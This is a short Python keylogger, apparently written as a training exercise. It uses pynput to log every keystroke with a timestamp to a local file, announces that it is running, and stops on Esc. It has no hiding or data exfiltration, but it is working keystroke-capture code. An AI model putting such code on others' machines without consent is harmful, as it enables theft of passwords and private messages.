import pynput
from pynput.keyboard import Key, Listener
from datetime import datetime

# Define the log file path.
# Change "key_log.txt" to your preferred file path, e.g., "/path/to/your/key_log.txt"
log_file = "/Users/yash/Desktop/skillcraft/key_log.txt"

def on_press(key):
    """
    This function is called whenever a key is pressed.
    It logs the key press with a timestamp to the specified file.
    """
    try:
        # Get the current timestamp
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        
        # Open the log file in append mode
        with open(log_file, "a") as f:
            # Write the timestamp and the key pressed to the file
            f.write(f"{timestamp} - {key.char}\n")
            
    except AttributeError:
        # Handle special keys (e.g., Shift, Ctrl, Alt, Space)
        with open(log_file, "a") as f:
            # Format the special key name for readability
            key_name = str(key).replace("Key.", "")
            f.write(f"{timestamp} - [{key_name.upper()}]\n")

def on_release(key):
    """
    This function is called whenever a key is released.
    It stops the listener if the 'Esc' key is pressed.
    """
    # To stop the keylogger, press the 'Esc' key.
    if key == Key.esc:
        print("Exiting keylogger.")
        return False

# --- Main part of the script ---
if __name__ == "__main__":
    print("Starting keylogger... Press 'Esc' to stop.")
    
    # Set up the listener to monitor key presses and releases.
    # The 'with' statement ensures the listener is properly managed.
    with Listener(on_press=on_press, on_release=on_release) as listener:
        # The listener runs in a separate thread, so we join it to the main thread.
        # This keeps the script running until the listener is stopped.
        listener.join()
